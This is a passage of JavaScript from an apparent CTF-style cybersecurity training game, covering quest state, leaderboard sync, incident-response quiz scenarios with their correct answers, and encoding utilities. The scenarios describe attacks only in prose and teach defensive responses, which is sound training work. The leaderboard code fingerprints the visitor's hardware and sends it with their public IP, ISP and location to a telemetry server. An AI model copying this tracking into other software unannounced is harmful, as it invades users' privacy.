        const clientId = String(parsed.clientId || '').trim() || `fs-${Math.random().toString(36).slice(2, 10)}${Date.now().toString(36).slice(-4)}`;
        const callsign = String(parsed.callsign || '').trim() || `Defender-${clientId.slice(-4).toUpperCase()}`;
        return {
          solvedQuests,
          solvedMeta,
          solvedTwists,
          twistBonusXp,
          xp,
          rank,
          activeQuestNum,
          clientId,
          callsign,
          startedAt: String(parsed.startedAt || ''),
          completedAt: String(parsed.completedAt || ''),
          timeSpentLabel: String(parsed.timeSpentLabel || ''),
          email: String(parsed.email || ''),
          roleTitle: String(parsed.roleTitle || ''),
          bio: String(parsed.bio || ''),
          socialUrl: String(parsed.socialUrl || ''),
          profileSubmitted: Boolean(parsed.profileSubmitted),
          wallOfFameSubmitted: Boolean(parsed.wallOfFameSubmitted),
          hwidTag: String(parsed.hwidTag || ''),
          ipLockStatus: String(parsed.ipLockStatus || ''),
          terminalUserVerified: Boolean(parsed.terminalUserVerified),
          terminalAuthMethod: String(parsed.terminalAuthMethod || ''),
          terminalAuthIdentity: String(parsed.terminalAuthIdentity || ''),
          terminalAuthProof: String(parsed.terminalAuthProof || '')
        };
      } catch (_e) {
        const cid = `fs-${Math.random().toString(36).slice(2, 10)}`;
        return {
          solvedQuests: [], solvedMeta: {}, solvedTwists: [], twistBonusXp: 0, xp: 0, rank: 0,
          activeQuestNum: 1, clientId: cid, callsign: `Defender-${cid.slice(-4).toUpperCase()}`,
          startedAt: '', completedAt: '', timeSpentLabel: '', roleTitle: '', bio: '', socialUrl: '',
          profileSubmitted: false, wallOfFameSubmitted: false, hwidTag: '', ipLockStatus: '',
          terminalUserVerified: false, terminalAuthMethod: '', terminalAuthIdentity: '', terminalAuthProof: ''
        };
      }
    }
    const ctfQuestState = loadCtfQuestState();
    function saveCtfQuestState() {
      try {
        const s = JSON.stringify(ctfQuestState);
        if (global.localStorage) global.localStorage.setItem(CTF_STATE_KEY, s);
        if (global.sessionStorage) global.sessionStorage.setItem(CTF_STATE_KEY, s);
      } catch (_e) { /* ignore */ }
    }
    const resolveCtfLeaderboardOrigin = () => {
      if (isLocalHostOrigin() || /\.trycloudflare\.com$/i.test(global.location.hostname || '')) return { ok: true, base: '' };
      const pubCfg = global.FS_CMS_PUBLISHED || {};
      const beacon = String((pubCfg.site && pubCfg.site.telemetryCollectorUrl) || pubCfg.publicBeaconUrl || '').trim();
      if (beacon && /^https:\/\/[^/]+/i.test(beacon)) {
        try { return { ok: true, base: new URL(beacon).origin }; } catch (_e) { return { ok: false, base: '' }; }
      }
      return { ok: false, base: '' };
    };
    let cachedHardwareMachineId = '';
    let ctfIdentityLockAlert = null;
    let stage1GuestHandshakeDone = false;

    async function computeTerminalAuthProof(method, identity) {
      const cleanMethod = String(method || '').trim().toLowerCase();
      const cleanId = String(identity || '').trim().toLowerCase();
      const raw = `FS-TERM-USER-v1|${cleanMethod}|${cleanId}`;
      try {
        if (global.crypto && global.crypto.subtle && typeof TextEncoder !== 'undefined') {
          const buf = await global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(raw));
          return Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
        }
      } catch (_e) { /* fallback */ }
      return '';
    }

    function getKnownLiveVisitorIps() {
      const out = new Set();
      const addIp = (val) => {
        const s = String(val || '').trim().replace(/^::ffff:/i, '').toLowerCase();
        if (/^(\d{1,3}\.){3}\d{1,3}$|^[0-9a-f:]{6,}$/i.test(s)) out.add(s);
      };
      if (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) addIp(ctfVisitorNet.ip);
      try {
        const holoNet = global.FS_HOLO && typeof global.FS_HOLO.getNetworkState === 'function'
          ? global.FS_HOLO.getNetworkState()
          : null;
        if (holoNet && holoNet.viewerIp) addIp(holoNet.viewerIp);
      } catch (_e) { /* ignore */ }
      if (isLocalHostOrigin()) {
        out.add('127.0.0.1');
        out.add('::1');
      }
      return [...out];
    }

    function isTerminalUserVerifiedForWof() {
      return Boolean(
        ctfQuestState.terminalUserVerified ||
        getTerminalRole() === 'user' ||
        getTerminalRole() === 'admin' ||
        Number(ctfQuestState.rank || 0) >= 3
      );
    }
    async function getOrComputeMachineId() {
      if (cachedHardwareMachineId) return cachedHardwareMachineId;
      try {
        let gpuInfo = 'gpu-std';
        try {
          const c = document.createElement('canvas');
          const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
          if (gl) {
            const dbg = gl.getExtension('WEBGL_debug_renderer_info');
            gpuInfo = dbg
              ? `${gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) || ''}|${gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || ''}`
              : String(gl.getParameter(gl.RENDERER) || 'webgl');
          }
        } catch (_e) { /* ignore */ }
        const scr = global.screen || {};
        const tz = (Intl && Intl.DateTimeFormat && Intl.DateTimeFormat().resolvedOptions().timeZone) || 'UTC';
        const hwRaw = [
          navigator.platform || '',
          navigator.hardwareConcurrency || 0,
          navigator.deviceMemory || 0,
          `${scr.width || 0}x${scr.height || 0}x${scr.colorDepth || 0}`,
          navigator.maxTouchPoints || 0,
          tz,
          gpuInfo
        ].join('||');
        if (global.crypto && global.crypto.subtle && typeof TextEncoder !== 'undefined') {
          const buf = await global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(`FS-HWID-2027|${hwRaw}`));
          const hex = Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
          cachedHardwareMachineId = `HW-${hex.slice(0, 16).toUpperCase()}`;
        } else {
          let h = 2166136261;
          for (let i = 0; i < hwRaw.length; i += 1) { h ^= hwRaw.charCodeAt(i); h = Math.imul(h, 16777619); }
          cachedHardwareMachineId = `HW-${(h >>> 0).toString(16).padStart(8, '0').toUpperCase()}A1B2C3D4`;
        }
      } catch (_e) {
        cachedHardwareMachineId = `HW-${String(ctfQuestState.clientId || '00000000').replace(/[^a-zA-Z0-9]/g, '').slice(0, 12).toUpperCase()}`;
      }
      return cachedHardwareMachineId;
    }

    function bindToExistingServerProfile(bp) {
      if (!bp || !bp.clientId) return;
      ctfQuestState.clientId = bp.clientId;
      if (bp.callsign) ctfQuestState.callsign = bp.callsign;
      if (Array.isArray(bp.solvedQuests)) {
        const merged = new Set([...(ctfQuestState.solvedQuests || []), ...bp.solvedQuests]);
        ctfQuestState.solvedQuests = [...merged];
      }
      recalcCtfProgress();
      saveCtfQuestState();
      ctfIdentityLockAlert = null;
    }

    async function syncCtfLeaderboardProfile(extraOpts) {
      const apiBase = resolveCtfLeaderboardOrigin();
      if (!apiBase.ok) return null;
      if (!isTerminalUserVerifiedForWof()) {
        return {
          ok: false,
          code: 'TERMINAL_USER_AUTH_REQUIRED',
          error: '🔒 TERMINAL USER ACCESS REQUIRED: Crack the TerminalDeck personal operator login inside TTY0 first to earn admission onto the Public Wall of Fame & Challengers Bulletin.'
        };
      }
      try {
        const opts = extraOpts && typeof extraOpts === 'object' ? extraOpts : {};
        const machineId = await getOrComputeMachineId();
        let authMethod = ctfQuestState.terminalAuthMethod || (getTerminalRole() === 'admin' ? 'admin' : (Number(ctfQuestState.rank || 0) >= 3 ? 'ctf-rank3' : ''));
        let authProof = ctfQuestState.terminalAuthProof || '';
        if (!authProof && authMethod === 'ip-login' && ctfQuestState.terminalAuthIdentity) {
          authProof = await computeTerminalAuthProof('ip-login', ctfQuestState.terminalAuthIdentity);
        } else if (!authProof && authMethod === 'callsign-login' && ctfQuestState.callsign) {
          authProof = await computeTerminalAuthProof('callsign-login', ctfQuestState.callsign);
        }
        const payload = {
          clientId: ctfQuestState.clientId,
          machineId,
          callsign: ctfQuestState.callsign,
          solvedQuests: ctfQuestState.solvedQuests,
          publicIp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) ? ctfVisitorNet.ip : '',
          location: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.loc) ? ctfVisitorNet.loc : 'Global Node',
          isp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.isp) ? ctfVisitorNet.isp : '',
          device: typeof getVisitorDeviceLabel === 'function' ? getVisitorDeviceLabel() : '',
          roleTitle: opts.roleTitle != null ? opts.roleTitle : (ctfQuestState.roleTitle || ''),
          bio: opts.bio != null ? opts.bio : (ctfQuestState.bio || ''),
          socialUrl: opts.socialUrl != null ? opts.socialUrl : (ctfQuestState.socialUrl || ''),
          email: opts.email != null ? opts.email : (ctfQuestState.email || ''),
          vpnConnected: Boolean(labVpnState && labVpnState.connected),
          startedAt: ctfQuestState.startedAt || '',
          submitProfile: Boolean(opts.submitProfile || opts.submitWallOfFame),
          submitWallOfFame: Boolean(opts.submitWallOfFame),
          terminalUserVerified: true,
          terminalAuthMethod: authMethod,
          terminalAuthProof: authProof
        };
        const resp = await fetch(`${apiBase.base}/api/public/ctf-leaderboard`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload)
        });
        const data = await resp.json().catch(() => null);
        if (resp.ok && data && data.ok && data.entry) {
          ctfIdentityLockAlert = null;
          ctfQuestState.hwidTag = data.entry.hwidTag || machineId.slice(0, 9);
          ctfQuestState.ipLockStatus = data.entry.ipLockStatus || 'VERIFIED_1IP_HWID';
          if (data.entry.startedAt) ctfQuestState.startedAt = data.entry.startedAt;
          if (data.entry.completedAt) ctfQuestState.completedAt = data.entry.completedAt;
          if (data.entry.timeSpentLabel) ctfQuestState.timeSpentLabel = data.entry.timeSpentLabel;
          if (data.entry.profileSubmitted) ctfQuestState.profileSubmitted = true;
          if (data.entry.wallOfFameSubmitted) ctfQuestState.wallOfFameSubmitted = true;
          saveCtfQuestState();
          if (typeof hydratePublicWallOfFame === 'function') hydratePublicWallOfFame();
          return data;
        }
        if (data && !data.ok) {
          // If this computer/IP ALREADY owns a profile and local session has 0 solves, automatically bind seamlessly to prevent duplicate profiles!
          if (data.code === 'PROFILE_ALREADY_EXISTS' && data.boundProfile && (ctfQuestState.solvedQuests || []).length === 0) {
            bindToExistingServerProfile(data.boundProfile);
            showToast(`🔒 Resumed your bound IP/Hardware profile: ${data.boundProfile.callsign}`);
            if (typeof hydratePublicWallOfFame === 'function') hydratePublicWallOfFame();
            return { ok: true, resumed: true, entry: data.boundProfile };
          }
          ctfIdentityLockAlert = {
            code: data.code || 'IDENTITY_LOCK',
            error: data.error || 'Identity / IP Lock rule rejected this update.',
            boundProfile: data.boundProfile || null
          };
          return data;
        }
        return null;
      } catch (_e) {
        return null;
      }
    }

    function isQuestUnlocked(q) {
      if (!q) return false;
      const req = Number(q.reqRank || 0);
      return ctfQuestState.rank >= req;
    }

    function getTierSolvedCounts() {
      const counts = { easy: 0, normal: 0, hard: 0, elite: 0 };
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      CTF_QUEST_CHAIN.forEach((q) => {
        if (solvedSet.has(q.id) && counts[q.tier] != null) counts[q.tier] += 1;
      });
      return counts;
    }

    function getActiveQuest() {
      const byNum = CTF_QUEST_CHAIN.find((q) => q.num === ctfQuestState.activeQuestNum);
      if (byNum && isQuestUnlocked(byNum)) return byNum;
      const firstOpen = CTF_QUEST_CHAIN.find((q) => isQuestUnlocked(q) && !ctfQuestState.solvedQuests.includes(q.id));
      return firstOpen || CTF_QUEST_CHAIN[0];
    }

    function findNextUnsolvedQuest(preferTier, afterNum = 0) {
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const pool = CTF_QUEST_CHAIN.filter((q) => isQuestUnlocked(q) && !solvedSet.has(q.id) && (!preferTier || q.tier === preferTier));
      if (!pool.length) return null;
      return pool.find((q) => q.num > afterNum) || pool[0];
    }

    /* ==================== REAL-TIME CYBERSECURITY TRAINING ARENA: LIVE PLOT TWIST ENGINE ==================== */
    const FS_PLOT_TWISTS = [
      {
        id: 'TWIST-01', atSolved: 1, act: 'ACT I // THE DECOY ALERT',
        headline: 'FALSE-FLAG DIVERSION DETECTED ON INTERNAL JUMP HOST',
        alert: 'That first C2 beacon was a noisy distraction! While Tier-1 SOC focused on the Base64 beacon, a second actor silently probed SSH keys & /etc/shadow from 10.10.14.9!',
        choices: {
          a: 'Shut off power to the entire datacenter immediately (destroys volatile memory)',
          b: 'Isolate 10.10.14.9 via firewall, capture live RAM/auth.log forensic snapshot, and rotate compromised SSH keys',
          c: 'Ignore the internal jump host because the external beacon is already blocked'
        },
        correct: 'b',
        winMsg: 'EXCELLENT BLUE-TEAM RESPONSE! Isolating the host while preserving volatile RAM + rotating keys stops lateral movement AND preserves courtroom-grade DFIR evidence (NIST SP 800-61).',
        failMsg: 'PLOT TWIST ESCALATION: Pulling power destroys volatile RAM artifacts (in-memory C2 keys), and ignoring internal telemetry lets the attacker persist undetected! Try the proper containment choice (respond B).'
      },
      {
        id: 'TWIST-02', atSolved: 3, act: 'ACT I // THE INSIDER TOKEN LEAK',
        headline: 'VALID CI/CD DEPLOY TOKEN EXPOSED IN PUBLIC .env.bak',
        alert: 'Plot Twist! The attacker never brute-forced your firewall — they authenticated cleanly using a production CI/CD deploy token leaked in an unignored backup file!',
        choices: {
          a: 'Revoke & rotate the exposed token immediately, audit CI/CD audit logs, remove secret from Git history, and enforce short-lived OIDC tokens',
          b: 'Delete .env.bak in a new commit and keep using the same API token',
          c: 'Block only the attacker IP without revoking the leaked secret'
        },
        correct: 'a',
        winMsg: 'CONTAINED! Deleting a file in a new Git commit leaves the secret forever in Git history — immediate revocation + OIDC short-lived credentials neutralizes credential replay.',
        failMsg: 'PLOT TWIST ESCALATION: Attackers scrape Git commit history within seconds and rotate IPs instantly! You MUST revoke & rotate the secret itself (respond A).'
      },
      {
        id: 'TWIST-03', atSolved: 6, act: 'ACT II // THE PHANTOM CRON RESPAWN',
        headline: 'PATCHED WEB SHELL RESPAWNED 47 SECONDS LATER!',
        alert: 'Plot Twist! You deleted the web shell from /var/www/html, yet 47 seconds later it reappeared! A rogue root crontab entry & hidden systemd timer are pulling the payload back on loop!',
        choices: {
          a: 'Keep deleting the web shell file manually every minute',
          b: 'Audit /etc/crontab, /var/spool/cron, and systemctl list-timers, disable the persistence unit, kill the reverse shell PID, and patch the initial upload flaw',
          c: 'Restart Apache without checking scheduled tasks'
        },
        correct: 'b',
        winMsg: 'PERSISTENCE ERADICATED! True Incident Response always hunts persistence mechanisms (cron, systemd timers, SSH authorized_keys, LD_PRELOAD) before declaring containment.',
        failMsg: 'PLOT TWIST ESCALATION: Deleting only the dropped symptom leaves the persistence engine active — the implant respawns automatically! Choose full persistence hunting (respond B).'
      },
      {
        id: 'TWIST-04', atSolved: 12, act: 'ACT II // SILENT DNS EXFILTRATION',
        headline: '420 MB EXFILTRATED DESPITE HTTP/HTTPS EGRESS BLOCK!',
        alert: 'Plot Twist! Your firewall blocked all outbound ports 80 & 443 — yet 420 MB still vanished! PCAP analysis reveals hex-encoded database rows tunneled inside UDP/53 DNS TXT queries to *.exfil-ops.invalid!',
        choices: {
          a: 'Allow unrestricted UDP/53 from every server directly to the internet',
          b: 'Force all DNS through an internal sinkholing resolver, block direct outbound port 53, alert on high-entropy long DNS subdomains, and quarantine the leaking host',
          c: 'Disable DNS logging so alerts stop firing'
        },
        correct: 'b',
        winMsg: 'DNS TUNNEL SEVERED! Enforcing internal recursive resolvers + monitoring query length/entropy stops covert C2 & data exfiltration cold.',
        failMsg: 'PLOT TWIST ESCALATION: Direct outbound UDP/53 bypasses HTTP proxies completely — attackers love DNS tunneling for silent exfiltration! Pick response B.'
      },
      {
        id: 'TWIST-05', atSolved: 20, act: 'ACT III // THE ROGUE JWT SIGNING KEY',
        headline: 'ATTACKER FORGED ADMIN JWT VIA RS256 -> HS256 DOWNGRADE',
        alert: 'Plot Twist! Someone just logged into the SOC portal as role="superadmin"! Your JWT library accepted alg:"HS256" signed using the server\'s own public RSA PEM certificate as the HMAC secret!',
        choices: {
          a: 'Trust the JWT header "alg" field dynamically on every incoming request',
          b: 'Pin the exact expected algorithm (RS256/EdDSA) server-side, reject "none" & mismatched algs, rotate signing keys, and invalidate active sessions',
          c: 'Base64-encode the JWT a second time for security'
        },
        correct: 'b',
        winMsg: 'AUTH HARDENED! Never let untrusted client headers choose the cryptographic verification algorithm — explicit server-side algorithm allowlisting eliminates JWT confusion attacks.',
        failMsg: 'PLOT TWIST ESCALATION: Base64 is encoding, not encryption, and trusting client "alg" headers guarantees forged admin tokens! Choose response B.'
      },
      {
        id: 'TWIST-06', atSolved: 35, act: 'ACT III // POISONED SUPPLY-CHAIN PACKAGE',
        headline: 'TYPOSQUATTED DEPENDENCY INJECTED INTO BUILD PIPELINE',
        alert: 'Plot Twist! While finishing Easy Tier, a build runner installed "crypt0-utils" (typosquatting "crypto-utils") whose postinstall script harvested CI secrets!',
        choices: {
          a: 'Pin exact dependency hashes in lockfiles, disable untrusted lifecycle scripts (--ignore-scripts), verify SBOM integrity, and rotate all CI secrets',
          b: 'Run npm install --force as root on production servers',
          c: 'Ignore lockfile integrity checksums to speed up builds'
        },
        correct: 'a',
        winMsg: 'SUPPLY CHAIN LOCKED DOWN! Lockfile hash pinning + disabling arbitrary install scripts + SBOM verification stops dependency confusion & typosquatting attacks.',
        failMsg: 'PLOT TWIST ESCALATION: Running untrusted package scripts as root hands attackers full build infrastructure control! Pick response A.'
      },
      {
        id: 'TWIST-07', atSolved: 50, act: 'ACT IV // RED-TEAM RANSOMWARE PRE-DETONATION',
        headline: 'ADVERSARY TARGETING BACKUP SNAPSHOTS ACROSS LAB-API-02!',
        alert: 'RED ALERT PLOT TWIST! The threat actor noticed your investigation and launched pre-ransomware wiper probes against local LVM/VSS snapshots on lab-api-02!',
        choices: {
          a: 'Pay the ransom immediately without checking backups',
          b: 'Sever lateral SMB/SSH segments, preserve immutable air-gapped 3-2-1 backups (append-only WORM), suspend compromised service accounts, and capture volatile IOCs',
          c: 'Store backup encryption keys in the same writable folder as production data'
        },
        correct: 'b',
        winMsg: 'RANSOMWARE DEFEATED! Air-gapped immutable 3-2-1 backups + immediate lateral segmentation make ransomware extortion completely ineffective.',
        failMsg: 'PLOT TWIST ESCALATION: Paying ransoms never guarantees decryption, and writable co-located backups get encrypted first! Choose response B.'
      },
      {
        id: 'TWIST-08', atSolved: 75, act: 'ACT IV // CLOUD IMDSv1 METADATA HEIST',
        headline: 'PDF PREVIEW ENDPOINT PIVOTED INTO 169.254.169.254!',
        alert: 'Plot Twist! A seemingly harmless invoice PDF generator accepted an internal URL, fetching temporary IAM admin credentials straight from Cloud Metadata IMDSv1!',
        choices: {
          a: 'Enforce IMDSv2 (session token required + hop-limit=1), strict outbound URL/IP allowlisting blocking RFC1918/link-local ranges, and rotate leaked IAM role credentials',
          b: 'Only block the literal word "localhost" with a regex',
          c: 'Give every web container full AdministratorAccess IAM policy'
        },
        correct: 'a',
        winMsg: 'SSRF METADATA HEIST NEUTRALIZED! IMDSv2 + strict CIDR egress blocks (blocking 169.254.169.254, 127.0.0.0/8, ::1) + least-privilege IAM shuts down cloud pivoting.',
        failMsg: 'PLOT TWIST ESCALATION: Regex filters for "localhost" are trivially bypassed via 169.254.169.254, decimal IPs, or DNS rebinding! Choose response A.'
      },
      {
        id: 'TWIST-09', atSolved: 100, act: 'ACT V // TRIPLE-CHAIN ZERO-DAY BUG BOUNTY',
        headline: '3 LOW-SEVERITY FINDINGS CHAINED INTO CVSS 9.6 ATO!',
        alert: 'Plot Twist! A triage report dismissed 3 minor findings separately (Open Redirect + Permissive CORS + Weak OAuth state) — but chained together they deliver 1-click Full Account Takeover!',
        choices: {
          a: 'Close all 3 reports as Informative because each looks small alone',
          b: 'Re-score the combined exploit chain at Critical CVSS, break every link (strict redirect allowlist, exact CORS origin check, cryptographic OAuth state + PKCE), and reward the researcher',
          c: 'Hide the bug report and hope nobody discovers the chain'
        },
        correct: 'b',
        winMsg: 'MASTER BUG BOUNTY TRIAGE! Elite security engineers always evaluate chained exploit impact — breaking all 3 links provides true defense-in-depth.',
        failMsg: 'PLOT TWIST ESCALATION: Real adversaries chain "low" bugs into Critical account takeovers every week! Evaluate full chain impact (respond B).'
      },
      {
        id: 'TWIST-10', atSolved: 136, act: 'ACT V // THE GHOST ARCHITECT UNMASKED',
        headline: 'ALL 5 CYBER-RANGE INTRUSIONS LINKED BY TLS CERT OPSEC SLIP!',
        alert: 'MAJOR PLOT TWIST! Correlating passive TLS SANs & build timestamps across all 5 Cyber-Range machines proves all attacks came from ONE coordinated APT cell!',
        choices: {
          a: 'Hack back into the suspect IP address without legal authority',
          b: 'Preserve forensic chain-of-custody (SHA-256 hashes + RFC 3161 UTC timestamps + IOC bundle) and submit an ethical incident report to national CERT / law enforcement authorities',
          c: 'Delete all forensic logs so the server looks clean'
        },
        correct: 'b',
        winMsg: 'ETHICAL WHITE-HAT MASTERY! Lawful DFIR chain-of-custody + CERT/police coordination turns technical attribution into real-world justice without crossing legal lines.',
        failMsg: 'PLOT TWIST ESCALATION: Unauthorized hack-backs are illegal and destroy admissibility in court, while wiping logs erases evidence! Choose ethical DFIR reporting (respond B).'
      },
      {
        id: 'TWIST-11', atSolved: 165, act: 'ACT VI // KUBERNETES PRIVILEGED POD BREAKOUT',
        headline: 'CONTAINER ESCAPE VIA hostPath:/ + CAP_SYS_ADMIN!',
        alert: 'Plot Twist! An application pod deployed with privileged:true and hostPath:/ mounted the underlying Kubernetes worker node filesystem!',
        choices: {
          a: 'Enforce Pod Security Standards (restricted), drop ALL Linux capabilities, forbid privileged/hostPath mounts via admission controller, and cordon/drain the compromised node',
          b: 'Run every microservice container as UID 0 root for convenience',
          c: 'Expose the Kubernetes API server anonymously on 0.0.0.0:6443'
        },
        correct: 'a',
        winMsg: 'CLUSTER SECURED! Restricted Pod Security Standards + dropping ALL capabilities + readOnlyRootFilesystem stops container breakout cold.',
        failMsg: 'PLOT TWIST ESCALATION: Privileged root pods are equivalent to root on the physical host! Enforce restricted Pod Security Standards (respond A).'
      },
      {
        id: 'TWIST-12', atSolved: 186, act: 'FINALE // THE QUANTUM DOUBLE-ENVELOPE BETRAYAL',
        headline: 'MASTER ARCHIVE LOCKED IN VIGENERE + REPEATING-KEY XOR + AES-256-GCM!',
        alert: 'FINAL PLOT TWIST! The adversary wrapped the final 15 capstone evidence shards in multi-layer Vigenere, Base32/Base58, Repeating-Key XOR, HMAC-SHA256 & AES-256-GCM! Use your built-in TerminalDeck CODEC LAB ("codec" / "autodecode") to shatter the final 15 locks and claim CISO Grandmaster!',
        choices: {
          a: 'Paste confidential evidence payloads into random untrusted third-party websites',
          b: 'Use TerminalDeck\'s zero-leak in-browser Crypto & Codec Lab ("codec", "autodecode", "vigenere-dec", "xor", "hmac", "aes-dec") offline with zero data leakage',
          c: 'Give up at 185/200 quests'
        },
        correct: 'b',
        winMsg: 'CAPSTONE READY! Never paste live incident evidence into third-party websites — local offline cryptographic tooling protects operational security (OPSEC) completely!',
        failMsg: 'PLOT TWIST ESCALATION: Pasting live incident tokens into external websites leaks client secrets to third-party logs! Use TerminalDeck\'s local built-in Codec Lab (respond B).'
      }
    ];
    let activePlotTwist = null;

    function getCurrentPlotTwistObj() {
      if (activePlotTwist) return activePlotTwist;
      const solvedN = ctfQuestState.solvedQuests.length;
      const doneSet = new Set(ctfQuestState.solvedTwists || []);
      const pending = FS_PLOT_TWISTS.find((t) => solvedN >= t.atSolved && !doneSet.has(t.id));
      return pending || FS_PLOT_TWISTS.find((t) => !doneSet.has(t.id)) || FS_PLOT_TWISTS[FS_PLOT_TWISTS.length - 1];
    }

    function printPlotTwistAlert(tw, isAutoTrigger) {
      if (!tw) return;
      activePlotTwist = tw;
      playHudSfx('glitch-pulse');
      const doneAlready = (ctfQuestState.solvedTwists || []).includes(tw.id);
      printLine('╔══════════════════════════════════════════════════════════════════╗', 'crit');
      printLine(`║ ⚡ LIVE PLOT TWIST // ${tw.id} :: ${tw.act}`, 'crit');
      printLine(`║ 🚨 ${tw.headline}`, 'warn');
      printLine('╚══════════════════════════════════════════════════════════════════╝', 'crit');
      printLine(`INTEL  : ${tw.alert}`, 'access');
      printLine(`  [A] ${tw.choices.a}`, 'sys');
      printLine(`  [B] ${tw.choices.b}`, 'sys');
      printLine(`  [C] ${tw.choices.c}`, 'sys');
      printLine(
        doneAlready
          ? `[✓ TWIST ALREADY CONTAINED] Re-test anytime via "respond A|B|C" or continue training via "hop next"!`
          : `[URGENT ACTION] Type "respond A", "respond B", or "respond C" to contain this live incident (+150 Bonus IR XP)!`,
        doneAlready ? 'ok' : 'warn'
      );
      if (isAutoTrigger && typeof pushCtfRadarEvent === 'function') {
        pushCtfRadarEvent(`PLOT TWIST ${tw.id}: ${tw.headline.slice(0, 26)}`, 'BLOCKED');
      }
    }

    /* ==================== FULL BUILT-IN ENCODER / DECODER / ENCRYPTOR / DECRYPTOR ENGINE ==================== */
    const B32_ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
    const B58_ALPHA = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
    const MORSE_MAP = {
      A: '.-', B: '-...', C: '-.-.', D: '-..', E: '.', F: '..-.', G: '--.', H: '....', I: '..', J: '.---',
      K: '-.-', L: '.-..', M: '--', N: '-.', O: '---', P: '.--.', Q: '--.-', R: '.-.', S: '...', T: '-',
      U: '..-', V: '...-', W: '.--', X: '-..-', Y: '-.--', Z: '--..',
      '0': '-----', '1': '.----', '2': '..---', '3': '...--', '4': '....-', '5': '.....',
      '6': '-....', '7': '--...', '8': '---..', '9': '----.', '-': '-....-', '_': '..--.-', '/': '-..-.'
    };
    const MORSE_REV = Object.fromEntries(Object.entries(MORSE_MAP).map(([k, v]) => [v, k]));

    function md5HexPure(str) {
      const bytes = typeof TextEncoder !== 'undefined'
        ? Array.from(new TextEncoder().encode(String(str)))
        : [...String(str)].map((c) => c.charCodeAt(0) & 0xff);
      const bitLen = bytes.length * 8;
      bytes.push(0x80);
      while ((bytes.length % 64) !== 56) bytes.push(0);
      for (let i = 0; i < 8; i += 1) bytes.push(i < 4 ? ((bitLen >>> (i * 8)) & 0xff) : 0);
      const s = [
        7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22,
        5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20,
        4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23,
        6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21
      ];
      const K = Array.from({ length: 64 }, (_, i) => Math.floor(Math.abs(Math.sin(i + 1)) * 0x100000000) >>> 0);
      let a0 = 0x67452301; let b0 = 0xefcdab89; let c0 = 0x98badcfe; let d0 = 0x10325476;
      const rol = (x, c) => ((x << c) | (x >>> (32 - c))) >>> 0;
      for (let off = 0; off < bytes.length; off += 64) {
        const M = new Uint32Array(16);
        for (let j = 0; j < 16; j += 1) {
          M[j] = (bytes[off + j * 4]) | (bytes[off + j * 4 + 1] << 8) | (bytes[off + j * 4 + 2] << 16) | (bytes[off + j * 4 + 3] << 24);
        }
        let A = a0; let B = b0; let C = c0; let D = d0;
        for (let i = 0; i < 64; i += 1) {
          let F; let g;
          if (i < 16) { F = (B & C) | ((~B) & D); g = i; }
          else if (i < 32) { F = (D & B) | ((~D) & C); g = (5 * i + 1) % 16; }
          else if (i < 48) { F = B ^ C ^ D; g = (3 * i + 5) % 16; }
          else { F = C ^ (B | (~D)); g = (7 * i) % 16; }
          const sum = (A + F + K[i] + M[g]) >>> 0;
          A = D; D = C; C = B; B = (B + rol(sum, s[i])) >>> 0;
        }
        a0 = (a0 + A) >>> 0; b0 = (b0 + B) >>> 0; c0 = (c0 + C) >>> 0; d0 = (d0 + D) >>> 0;
      }
      const toLeHex = (n) => [0, 8, 16, 24].map((sh) => ((n >>> sh) & 0xff).toString(16).padStart(2, '0')).join('');
      return toLeHex(a0) + toLeHex(b0) + toLeHex(c0) + toLeHex(d0);
    }

    const FS_CODEC = {
      b64enc(s) {
        const bytes = new TextEncoder().encode(String(s));
        let bin = '';
        bytes.forEach((b) => { bin += String.fromCharCode(b); });
        return global.btoa(bin);
      },
      b64dec(s) {
        const norm = String(s).replace(/-/g, '+').replace(/_/g, '/').replace(/\s+/g, '');
        const pad = norm.length % 4 ? norm + '='.repeat(4 - (norm.length % 4)) : norm;
        const raw = global.atob(pad);
        const arr = Uint8Array.from(raw, (c) => c.charCodeAt(0));
        return new TextDecoder('utf-8', { fatal: false }).decode(arr);
      },
      b32enc(s) {
        const bytes = new TextEncoder().encode(String(s));
        let bits = 0; let val = 0; let out = '';
        for (const b of bytes) {
          val = (val << 8) | b;
          bits += 8;
          while (bits >= 5) { out += B32_ALPHA[(val >>> (bits - 5)) & 31]; bits -= 5; }
        }
        if (bits > 0) out += B32_ALPHA[(val << (5 - bits)) & 31];
        while (out.length % 8) out += '=';
        return out;
      },
      b32dec(s) {
        const clean = String(s).toUpperCase().replace(/[^A-Z2-7]/g, '');
        let bits = 0; let val = 0; const bytes = [];
        for (const ch of clean) {
          const idx = B32_ALPHA.indexOf(ch);
          if (idx < 0) continue;
          val = (val << 5) | idx;
          bits += 5;
          if (bits >= 8) { bytes.push((val >>> (bits - 8)) & 0xff); bits -= 8; }
        }
        return new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(bytes));
      },
      b58enc(s) {
        const bytes = new TextEncoder().encode(String(s));
        if (!bytes.length) return '';
        const digits = [0];
        for (let i = 0; i < bytes.length; i += 1) {
          let carry = bytes[i];
          for (let j = 0; j < digits.length; j += 1) {
            carry += digits[j] << 8;
            digits[j] = carry % 58;
            carry = Math.floor(carry / 58);
          }
          while (carry > 0) { digits.push(carry % 58); carry = Math.floor(carry / 58); }
        }
        let out = '';
